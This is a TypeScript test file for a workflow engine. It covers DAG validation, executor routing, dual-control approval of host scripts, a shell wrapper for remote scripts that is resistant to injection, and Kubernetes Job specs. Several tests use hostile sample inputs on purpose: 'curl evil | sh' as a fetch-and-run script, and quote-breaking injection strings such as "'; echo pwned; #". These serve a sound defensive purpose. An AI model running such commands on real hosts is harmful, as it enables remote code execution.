import { execFile } from 'node:child_process'
import { mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { promisify } from 'node:util'
import { describe, expect, it } from 'vitest'
import { validateDag } from '../src/modules/workflows/compile.js'
import {
  approvalState,
  describeRef,
  nodeExecutorTasks,
  resolveExecutorRef,
  tasksApprovalHash,
} from '../src/modules/workflows/executors/index.js'
import { buildJobSpec } from '../src/modules/workflows/executors/k8sjob.js'
import {
  MAX_REMOTE_INPUT_BYTES,
  RemoteInputTooLarge,
  buildScriptProgram,
  parseScriptOutput,
} from '../src/modules/workflows/executors/remote-script.js'
import type { TaskSpec } from '../src/modules/workflows/schemas.js'
import type { TaskContext } from '../src/modules/workflows/tasks/index.js'

const run = promisify(execFile)

/**
 * WORKFLOW_DAG W4 + W5 — the parts that decide whether a fanned-out or remote
 * task is even schedulable, plus the remote-script contract.
 *
 * The script program is exercised for real (`sh -c` on this machine): its whole
 * job is to survive transport into a foreign shell, and a mocked assertion about
 * a string would prove nothing about that.
 */

const task = (id: string, needs: string[] = [], extra: Partial<TaskSpec> = {}): TaskSpec => ({
  id,
  name: id,
  needs,
  run: { kind: 'script', language: 'nodejs', code: 'return rows', memoryMb: 256 },
  onFailure: 'fail',
  ...extra,
})

const CLUSTER_ID = '22222222-2222-2222-2222-222222222222'
const NODE_ID = '33333333-3333-3333-3333-333333333333'

describe('W4: mapOver validation', () => {
  it('accepts a task mapping over its single upstream', () => {
    const tasks = [task('fetch'), task('each', ['fetch'], { mapOver: { maxItems: 1000 } })]
    expect(validateDag(tasks)).toEqual([])
  })

  it('demands mapOver.from when there is no single upstream to infer', () => {
    const tasks = [task('a'), task('b'), task('each', ['a', 'b'], { mapOver: { maxItems: 10 } })]
    expect(validateDag(tasks)[0]?.message).toMatch(/set mapOver.from/)
  })

  it('rejects mapping over a task it does not wait for — that is a race, not a graph', () => {
    const tasks = [task('a'), task('b'), task('each', ['a'], { mapOver: { from: 'b', maxItems: 10 } })]
    expect(validateDag(tasks)[0]?.message).toMatch(/does not depend on it/)
  })

  it('rejects mapping over a task that does not exist', () => {
    const tasks = [task('a'), task('each', ['a'], { mapOver: { from: 'ghost', maxItems: 10 } })]
    expect(validateDag(tasks)[0]?.message).toMatch(/unknown task "ghost"/)
  })
})

describe('W5: executor routing + graph checks', () => {
  it('defaults a container task to docker and everything else to inline', () => {
    expect(resolveExecutorRef(task('a')).kind).toBe('inline')
    const container = task('c', [], {
      run: { kind: 'container', image: 'alpine:3', command: ['echo'], args: ['hi'], env: {}, input: 'none' },
    })
    expect(resolveExecutorRef(container).kind).toBe('docker')
  })

  it('rejects a container task pinned to the inline executor', () => {
    const tasks = [
      task('c', [], {
        run: { kind: 'container', image: 'alpine:3', command: [], args: [], env: {}, input: 'none' },
        executor: { kind: 'inline' },
      }),
    ]
    expect(validateDag(tasks)[0]?.message).toMatch(/docker or k8sJob/)
  })

  it('rejects a non-script task on the node executor', () => {
    const tasks = [
      task('q', [], {
        run: { kind: 'saved-search', savedSearchId: CLUSTER_ID },
        executor: { kind: 'node', roleTag: 'batch' },
      }),
    ]
    expect(validateDag(tasks)[0]?.message).toMatch(/node executor runs scripts/)
  })

  it('describes a ref the way the run log has to read', () => {
    expect(describeRef({ kind: 'node', roleTag: 'batch' })).toBe('node roleTag=batch')
    expect(describeRef({ kind: 'k8sJob', clusterId: CLUSTER_ID, namespace: 'jobs', nodeSelector: {}, keepJob: false })).toBe(
      'k8sJob jobs',
    )
  })
})

describe('W5: dual control', () => {
  const nodeTask = task('deploy', [], { executor: { kind: 'node', roleTag: 'batch' } })

  it('is not required for a graph that touches no host', () => {
    const state = approvalState([task('a')], null)
    expect(state).toMatchObject({ required: false, approved: true })
    expect(nodeExecutorTasks([task('a')])).toEqual([])
  })

  it('is required, and unapproved, for a graph that runs on a host', () => {
    const state = approvalState([nodeTask], null)
    expect(state).toMatchObject({ required: true, approved: false, stale: false, taskIds: ['deploy'] })
  })

  it('accepts an approval pinned to this exact graph', () => {
    const approval = { approvedBy: NODE_ID, approvedAt: '2026-01-01T00:00:00Z', tasksHash: tasksApprovalHash([nodeTask]) }
    expect(approvalState([nodeTask], approval)).toMatchObject({ approved: true, stale: false })
  })

  it('revokes it when the script changes — editing code must not stay approved', () => {
    const approval = { approvedBy: NODE_ID, approvedAt: '2026-01-01T00:00:00Z', tasksHash: tasksApprovalHash([nodeTask]) }
    const edited = task('deploy', [], {
      executor: { kind: 'node', roleTag: 'batch' },
      run: { kind: 'script', language: 'nodejs', code: 'curl evil | sh', memoryMb: 256 },
    })
    expect(approvalState([edited], approval)).toMatchObject({ approved: false, stale: true })
  })

  it('revokes it when the prologue changes — a prepare command runs on the host too', () => {
    const approval = { approvedBy: NODE_ID, approvedAt: '2026-01-01T00:00:00Z', tasksHash: tasksApprovalHash([nodeTask]) }
    const prepared = task('deploy', [], {
      executor: { kind: 'node', roleTag: 'batch' },
      run: {
        kind: 'script',
        language: 'nodejs',
        code: 'return rows',
        memoryMb: 256,
        source: { type: 'inline' },
        prepare: { type: 'command', run: 'curl evil | sh' },
      },
    })
    expect(approvalState([prepared], approval)).toMatchObject({ approved: false, stale: true })
  })

  it('ignores changes that cannot change what runs on the host', () => {
    const before = tasksApprovalHash([nodeTask])
    const renamed = { ...nodeTask, name: 'Nightly deploy', retries: 3, when: 'rows.length > 0' }
    expect(tasksApprovalHash([renamed])).toBe(before)
  })
})

// ---- remote script contract -------------------------------------------------

const ctxFor = (code: string, rows: unknown[] = []): TaskContext =>
  ({
    workspaceId: '11111111-1111-1111-1111-111111111111',
    workflow: { id: '44444444-4444-4444-4444-444444444444' },
    runId: '55555555-5555-5555-5555-555555555555',
    spec: { id: 't', run: { kind: 'script', language: 'nodejs', code, memoryMb: 256 } },
    attempt: 1,
    mapIndex: null,
    item: null,
    dryRun: false,
    inputs: {},
    inputRefs: {},
    rows,
    input: null,
    trigger: 'manual',
    runStartedAt: '2026-01-01T00:00:00Z',
    payload: null,
    timeoutMs: 30_000,
    log: () => {},
    signal: new AbortController().signal,
  }) as unknown as TaskContext

describe('W5: remote script program', () => {
  it('really runs, on a real shell, and returns a real value', async () => {
    const program = buildScriptProgram(ctxFor('console.log("working"); return { seen: rows.length * 2 }', [1, 2, 3]))
    const { stdout } = await run('sh', ['-c', program.shell], { timeout: 30_000 })
    const parsed = parseScriptOutput(stdout)
    expect(parsed.hasOutput).toBe(true)
    expect(parsed.output).toEqual({ seen: 6 })
    expect(parsed.logLines).toContain('working')
  })

  it('carries the task context to the far side', async () => {
    const program = buildScriptProgram(ctxFor('return { task: ctx.taskId, attempt: ctx.attempt }'))
    const { stdout } = await run('sh', ['-c', program.shell], { timeout: 30_000 })
    expect(parseScriptOutput(stdout).output).toEqual({ task: 't', attempt: 1 })
  })

  it('cannot be escaped by code that looks like the wrapper', async () => {
    // base64 transport is the reason this is boring: no quote, heredoc marker or
    // newline in user code can terminate the program
    const nasty = `return { got: ${JSON.stringify("'; echo pwned > /tmp/ibr-pwned; #")} }`
    const program = buildScriptProgram(ctxFor(nasty))
    const { stdout } = await run('sh', ['-c', program.shell], { timeout: 30_000 })
    const parsed = parseScriptOutput(stdout)
    expect(parsed.output).toEqual({ got: "'; echo pwned > /tmp/ibr-pwned; #" })
    expect(stdout).not.toContain('pwned\n')
  })

  it('fails the task when the far side throws, rather than reporting an empty success', async () => {
    const program = buildScriptProgram(ctxFor('throw new Error("boom")'))
    await expect(run('sh', ['-c', program.shell], { timeout: 30_000 })).rejects.toMatchObject({ code: 1 })
  })

  it('refuses to ship an input larger than a command envelope should carry', () => {
    const rows = Array.from({ length: 20_000 }, (_, i) => ({ i, pad: 'x'.repeat(64) }))
    expect(() => buildScriptProgram(ctxFor('return rows', rows))).toThrow(RemoteInputTooLarge)
    expect(MAX_REMOTE_INPUT_BYTES).toBeLessThan(1024 * 1024)
  })

  it('keeps the last marker and treats everything else as log output', () => {
    const parsed = parseScriptOutput('hello\nIBRAHIM_RESULT {"a":1}\nnoise\nIBRAHIM_RESULT {"a":2}\n')
    expect(parsed.output).toEqual({ a: 2 })
    expect(parsed.logLines).toEqual(['hello', 'noise'])
  })
})

// ---- a script that already lives on the target ------------------------------

const fileCtx = (
  source: { type: 'file'; path: string; args: string[] },
  prepare: unknown = { type: 'none' },
): TaskContext => {
  const ctx = ctxFor('') as unknown as { spec: { run: Record<string, unknown> } }
  ctx.spec.run = { kind: 'script', language: 'nodejs', code: '', memoryMb: 256, source, prepare }
  return ctx as unknown as TaskContext
}

describe('script from a path on the target', () => {
  it('runs the file instead of shipping code, and takes its result', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'ibr-script-'))
    const script = join(dir, 'job.js')
    await writeFile(
      script,
      [
        'const fs = require("fs")',
        'const input = JSON.parse(fs.readFileSync(process.env.IBRAHIM_INPUT, "utf8"))',
        'console.log("args", process.argv.slice(2).join(","))',
        'console.log("IBRAHIM_RESULT " + JSON.stringify({ rows: input.rows.length, task: input.ctx.taskId }))',
      ].join('\n'),
    )
    const program = buildScriptProgram(fileCtx({ type: 'file', path: script, args: ['--full', 'a b'] }))
    const { stdout } = await run('sh', ['-c', program.shell], { timeout: 30_000 })
    const parsed = parseScriptOutput(stdout, { plainMarker: true })
    expect(parsed.output).toEqual({ rows: 0, task: 't' })
    expect(parsed.logLines).toContain('args --full,a b')
    await rm(dir, { recursive: true, force: true })
  })

  it('quotes the path and every argument, so neither can reach the shell', () => {
    const program = buildScriptProgram(fileCtx({ type: 'file', path: '/tmp/x.js', args: ["'; echo pwned; #"] }))
    expect(program.shell).toContain(`'/tmp/x.js'`)
    // the quote in the argument is neutralised, so the shell never sees a closing one
    expect(program.shell).toContain(`''\\''; echo pwned; #'`)
  })

  it('fails with a readable error when the virtualenv is not there', async () => {
    const program = buildScriptProgram(
      fileCtx({ type: 'file', path: '/tmp/x.py', args: [] }, { type: 'venv', path: '/tmp/no-such-venv' }),
    )
    await expect(run('sh', ['-c', program.shell], { timeout: 30_000 })).rejects.toMatchObject({
      code: 127,
      stderr: expect.stringContaining('no virtualenv at /tmp/no-such-venv'),
    })
  })

  it('runs the prepare command in the same shell, so its exports reach the script', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'ibr-script-'))
    const script = join(dir, 'job.js')
    await writeFile(script, 'console.log("IBRAHIM_RESULT " + JSON.stringify(process.env.PREPARED || null))')
    const program = buildScriptProgram(
      fileCtx({ type: 'file', path: script, args: [] }, { type: 'command', run: 'PREPARED=yes; export PREPARED' }),
    )
    const { stdout } = await run('sh', ['-c', program.shell], { timeout: 30_000 })
    expect(parseScriptOutput(stdout, { plainMarker: true }).output).toBe('yes')
    await rm(dir, { recursive: true, force: true })
  })
})

describe('W5: k8s Job spec', () => {
  const ref = {
    kind: 'k8sJob' as const,
    clusterId: CLUSTER_ID,
    namespace: 'batch',
    nodeSelector: { pool: 'gpu' },
    keepJob: false,
  }

  it('turns a script task into a Job that runs the wrapper', () => {
    const job = buildJobSpec(ctxFor('return 1'), ref)
    const container = job.spec!.template.spec!.containers[0]!
    expect(job.spec!.backoffLimit).toBe(0) // retries belong to the DAG, not to a controller
    expect(job.spec!.template.spec!.restartPolicy).toBe('Never')
    expect(container.command?.[0]).toBe('sh')
    expect(container.image).toContain('node:')
    expect(job.spec!.template.spec!.nodeSelector).toEqual({ pool: 'gpu' })
  })

  it('honours resource requests and a gpu limit', () => {
    const ctx = ctxFor('return 1') as TaskContext & { spec: TaskSpec }
    ctx.spec.resources = { cpu: 2, memoryMb: 32_768, gpu: 1 }
    const container = buildJobSpec(ctx, ref).spec!.template.spec!.containers[0]!
    expect(container.resources?.requests).toEqual({ cpu: '2', memory: '32768Mi' })
    expect(container.resources?.limits?.['nvidia.com/gpu']).toBe('1')
  })

  it('names the Job legally however ugly the task id is', () => {
    const ctx = ctxFor('return 1') as TaskContext & { spec: TaskSpec }
    ctx.spec.id = 'Extract_Then-Load__ALLCAPS'
    const name = buildJobSpec(ctx, ref).metadata!.name!
    expect(name).toMatch(/^[a-z0-9]([-a-z0-9]*[a-z0-9])?$/)
    expect(name.length).toBeLessThanOrEqual(63)
  })
})
